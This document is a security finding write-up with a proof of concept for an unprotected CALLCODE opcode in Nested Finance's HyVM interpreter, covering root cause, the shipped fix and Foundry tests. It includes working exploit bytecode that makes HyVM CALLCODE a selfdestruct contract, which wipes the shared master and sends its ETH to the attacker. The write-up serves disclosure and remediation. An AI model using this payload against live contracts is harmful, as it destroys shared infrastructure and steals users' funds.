# Unprotected `CALLCODE` lets anyone destroy the Nested Finance HyVM master

> **Vulnerability classes:** vuln/logic/missing-check · vuln/access-control/missing-modifier · vuln/permanent-brick
>
> **Reproduction:** the test deploys the **real, audited, on-chain HyVM master bytecode** (mainnet `0xCB70efa43300Cd9B7eF4ed2087ceA7f7f6f3c195`, `NestedFi/HyVM@4e760d4`) unmodified and executes the real exploit: a crafted HyVM program that `CALLCODE`s an attacker contract whose code `SELFDESTRUCT`s — destroying the shared interpreter and draining its balance.

<!-- source-auditvault: https://github.com/Auditware/AuditVault/blob/main/findings/29663-unprotected-callcode-allows-anyone-to-destroy-the-hyvm-maste.md -->
<!-- date: 2023-02 -->

## Summary

HyVM is a Huff-written EVM interpreter ("EVM hypervisor") by Nested Finance: its
calldata **is** an EVM-bytecode program that it executes opcode-by-opcode. Trail of
Bits finding **TOB-NESTED** (2023-02 security review) reports that HyVM's `op_callcode`
handler runs a real `CALLCODE` opcode with **no restriction**. Because `CALLCODE`
executes the callee's code in the **caller's** (HyVM's) context, any account can submit
a program that `CALLCODE`s a contract whose code runs `SELFDESTRUCT` — the `SELFDESTRUCT`
then executes *as the HyVM master*, permanently destroying the shared interpreter for
every user and forwarding its balance to the attacker.

## Root cause

The audited master was deployed from the **no-verifier** HyVM build, in which the
`CHECK_CALLCODE()` guard macro is empty:

```huff
// src/abstracts/no-verifier.huff
#define macro CHECK_CALLCODE() = takes(0) returns (0) {
}
```

and `op_callcode` performs the raw opcode (Figure 1.1 in the ToB report,
`HyVM.huff#L682-L698`):

```huff
op_callcode:
    ... swap3 FIX_MEMOFFSET() swap3 swap5 FIX_MEMOFFSET() swap5
    CHECK_CALLCODE()   // <-- no-op: no restriction whatsoever
    callcode           // <-- real CALLCODE to an attacker-chosen address
    CONTINUE()
```

`CALLCODE` (like `DELEGATECALL`) executes the target's code in HyVM's own storage/address
context, so a `SELFDESTRUCT` reached through it destroys HyVM itself. The vendored real
Huff source is under [`src/hyvm-huff-source/`](src/hyvm-huff-source/) and the exact
audited runtime bytecode that is deployed is in
[`src/hyvm_master_runtime.hex`](src/hyvm_master_runtime.hex).

Nested Finance fixed this in `NestedFi/HyVM@5ede72f` ("fix: revert for callcode opcode
(#39)"), which replaces the handler body with `0x00 0x00 revert`.

## Exploit walkthrough (with numbers)

The exploit `program` submitted to HyVM is plain EVM bytecode:

```
6000 6000 6000 6000 6000   // PUSH1 0 x5  -> retSize, retOffset, argsSize, argsOffset, value
73 <destroyer 20 bytes>    // PUSH20 destroyer
5a                         // GAS   (forward all gas -> top of stack)
f2                         // CALLCODE(gas, destroyer, 0, 0,0, 0,0)
00                         // STOP
```

The `destroyer` runtime is `selfdestruct(attacker)`.

1. The HyVM master is deployed with the real audited bytecode and holds **5 ETH**
   (`address(hyvm).code.length == 5376`, balance `5e18`).
2. The attacker submits the `program` above with a direct call — no privilege required.
3. HyVM's unprotected `op_callcode` executes `CALLCODE` into `destroyer`. Running in the
   master's context, `destroyer`'s `SELFDESTRUCT` marks the **master** for destruction and
   sends its **5 ETH** to the attacker.
4. Harm: `address(hyvm).code.length == 0` (interpreter bricked), `hyvm.balance == 0`,
   `attacker.balance == 5 ETH`. A subsequent legitimate HyVM payload now returns success
   but executes **no code** — exactly the ToB exploit scenario where a Nested wallet's
   `delegatecall` into HyVM silently does nothing and the user's position is liquidated.

```mermaid
sequenceDiagram
    actor Eve as Attacker
    participant HyVM as HyVM master (real audited bytecode)
    participant D as Destroyer (selfdestruct)
    Note over HyVM: deployed with 5 ETH, code = 5376 bytes
    Eve->>HyVM: call(program = ...PUSH20 D#59; GAS#59; CALLCODE#59; STOP)
    HyVM->>D: CALLCODE (runs D's code in HyVM context)
    D-->>HyVM: SELFDESTRUCT(attacker) executes AS the master
    Note over HyVM: code wiped -> length 0, balance -> 0
    HyVM-->>Eve: 5 ETH forwarded to attacker
    Note over HyVM: every later user payload now succeeds but runs no code
```

## Fix

**Make HyVM's CALLCODE opcode revert.** The HyVM master's `op_callcode` handler now runs
`0x00 0x00 revert` instead of executing a real `CALLCODE`. This is the fix Nested Finance shipped
([NestedFi/HyVM@5ede72f](https://github.com/NestedFi/HyVM/commit/5ede72f6cf856bd0331c960f13cbbe533dba23d2),
"fix: revert for callcode opcode (#39)"). Every other opcode handler, the jump table and the
`Exploit` are unchanged.

The source-level change in `HyVM.huff`, as shipped:

```diff
     op_callcode:
-        // takes            // [gas, address, value, argsOffset, argsSize, retOffset, retSize]
-        // fix argsOffset
-        swap3               // [argsOffset, address, value, gas, argsSize, retOffset, retSize]
-        FIX_MEMOFFSET()     // [hyvmArgsOffset, address, value, gas, argsSize, retOffset, retSize]
-        swap3               // [gas, address, value, hyvmArgsOffset, argsSize, retOffset, retSize]
-
-        // fix retOffset
-        swap5               // [retOffset, address, value, hyvmArgsOffset, argsSize, gas, retSize]
-        FIX_MEMOFFSET()     // [hyvmRetOffset, address, value, hyvmArgsOffset, argsSize, gas, retSize]
-        swap5               // [gas, address, value, hyvmArgsOffset, argsSize, hyvmRetOffset, retSize]
-
-        // check can call
-        CHECK_CALLCODE()    // [gas, address, value, hyvmArgsOffset, argsSize, hyvmRetOffset, retSize]
-
-        callcode            // [success]
-        CONTINUE()
+        // callcode is deprecated and generally considered unsafe
+        0x00 0x00 revert
```

The PoC deploys the audited runtime from the hex constant `HYVM_MASTER_RUNTIME`, so the patch
applies the same change to that bytecode (hex shortened here; full line in `patch/fix.diff`):

```diff
-
-    bytes internal constant HYVM_MASTER_RUNTIME = hex"6000602061…5b926103400192946103400194f2600051803560f81c…f01c565b61034001f3…";
+    // FIX (NestedFi/HyVM@5ede72f): op_callcode (handler at 0x11c9) is now PUSH1 0 PUSH1 0 REVERT; the rest of the old handler is unreachable, filled with INVALID (0xfe).
+    bytes internal constant HYVM_MASTER_RUNTIME = hex"6000602061…5b" hex"60006000fd" hex"fefe…fe" hex"5b61034001f3…";
```

The 39 body bytes of the handler (offsets `0x11ca`–`0x11f0`, reached through jump-table entry
`0xf2` → `0x11c9`) held `SWAP3 FIX_MEMOFFSET SWAP3 SWAP5 FIX_MEMOFFSET SWAP5 CALLCODE CONTINUE()`.
They become `PUSH1 0 PUSH1 0 REVERT` followed by 34 unreachable `INVALID` bytes. The runtime stays
5376 bytes long, so no offset moves.

**Why it stops the exploit.** The attack needs HyVM to execute a real `CALLCODE` into the
`Destroyer`, so that its `SELFDESTRUCT` runs as the master. Now, when the interpreter dispatches
the program's `0xf2` byte, the whole HyVM call reverts before any foreign code runs.
`hyvm.call(program)` returns `false` and `run()` reverts at
`require(ok, "hyvm accepted the malicious callcode program")`. The master keeps its 5376 bytes of
code, no ETH moves, and the next user's program still runs. In the direct-call model the master
keeps its 5 ETH after the transaction ends.

**Provenance.** Trail of Bits' short-term recommendation (TOB-NESTED, 2023-02 review) was to
remove the `callcode` opcode and document the removal. Nested did that in commit `5ede72f`: the
handler reverts and the README lists it as a HyVM/EVM divergence. The patch adopts that commit's
`HyVM.huff` change only. No Huff compiler is available in this setup, so the change was not
recompiled from source. It was applied in place to the deployed bytecode. A recompile would also
shift every later handler offset and the jump table. Behaviour is the same either way: the
`0xf2` handler reverts with empty data.

**Verified with Foundry.** The patched copy of the PoC's contracts is
[patch/src/test/29663-unprotected-callcode-allows-anyone-to-destroy-the-hyvm-maste.sol](patch/src/test/29663-unprotected-callcode-allows-anyone-to-destroy-the-hyvm-maste.sol);
[test/29663-unprotected-callcode-allows-anyone-to-destroy-the-hyvm-maste_patch.sol](test/29663-unprotected-callcode-allows-anyone-to-destroy-the-hyvm-maste_patch.sol)
runs the same attack against it.

```bash
forge test --offline -vv
```

| Test | Result |
|---|---|
| `test_anyone_can_destroy_the_hyvm_master` (control, original code) | PASS: master code 5376 → 0 bytes, its 5 ETH sent to the attacker, later calls run no code |
| `test_patched_exploitBlocked` (same attack, patched code) | PASS: `run{value: 5 ether}()` reverts with `hyvm accepted the malicious callcode program`; master code still 5376 bytes, attacker keeps its 10 ETH, master still returns 42 for a program |
| `test_patched_directCallcodeProgramCannotDestroyMaster` (attacker calls HyVM directly) | PASS: the CALLCODE program returns `false`; after the transaction the master still has 5376 bytes of code and its 5 ETH, the attacker gets 0 |
| `test_patched_honestProgramsStillRun` (functionality) | PASS: a RETURN program gives 42 by direct call and by delegatecall (the Nested wallet pattern); a CALL program gets 7 back from its callee |

**Try it.** In the EVM Playground above, switch from **Vulnerable** to **Patched** to replay the
same attack against the fixed HyVM. "Go to the fix" stops on `hyvm.call(program)`, the call that
now fails because HyVM refuses the CALLCODE opcode.

## Reproduction

```bash
_shared/run-poc/run_poc.sh 29663-unprotected-callcode-allows-anyone-to-destroy-the-hyvm-maste_exp -vvvvv
```

Expected result: `1 passed`. The single test in
[`test/29663-unprotected-callcode-allows-anyone-to-destroy-the-hyvm-maste_exp.sol`](test/29663-unprotected-callcode-allows-anyone-to-destroy-the-hyvm-maste_exp.sol)
deploys the real HyVM master, runs the exploit, and asserts the master's code is wiped
(`code.length == 0`), its 5 ETH is drained, the attacker received it, and a later HyVM
call succeeds while executing nothing. The exploit runs in `setUp()` so Foundry finalizes
the (Paris-semantics, end-of-transaction) `SELFDESTRUCT` before the assertions observe it.

## Sources

- [AuditVault finding #29663](https://github.com/Auditware/AuditVault/blob/main/findings/29663-unprotected-callcode-allows-anyone-to-destroy-the-hyvm-maste.md)
- [Trail of Bits — Nested Finance smart-contract security review (2023-02), TOB-NESTED](https://github.com/trailofbits/publications/blob/master/reviews/2023-02-nestedfinance-smartcontracts-securityreview.pdf)
- [Vulnerable HyVM at the deployed/audited commit `NestedFi/HyVM@4e760d4`](https://github.com/NestedFi/HyVM/tree/4e760d4/src/HyVM.huff) (`op_callcode` at `HyVM.huff#L682`)
- [Fix commit `NestedFi/HyVM@5ede72f` — revert for callcode opcode (#39)](https://github.com/NestedFi/HyVM/commit/5ede72f6cf856bd0331c960f13cbbe533dba23d2)
